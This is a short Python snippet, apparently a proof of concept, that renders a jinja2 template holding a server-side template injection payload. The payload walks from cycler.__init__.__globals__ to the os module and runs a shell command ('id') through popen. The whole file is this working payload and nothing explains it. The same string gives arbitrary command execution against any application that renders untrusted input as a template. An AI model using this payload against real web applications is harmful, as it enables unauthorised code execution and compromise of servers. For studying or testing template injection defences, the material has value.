from jinja2 import Environment
PAYLOAD = "{{ cycler.__init__.__globals__.os.popen('id').read() }}"
Environment().from_string(PAYLOAD).render()
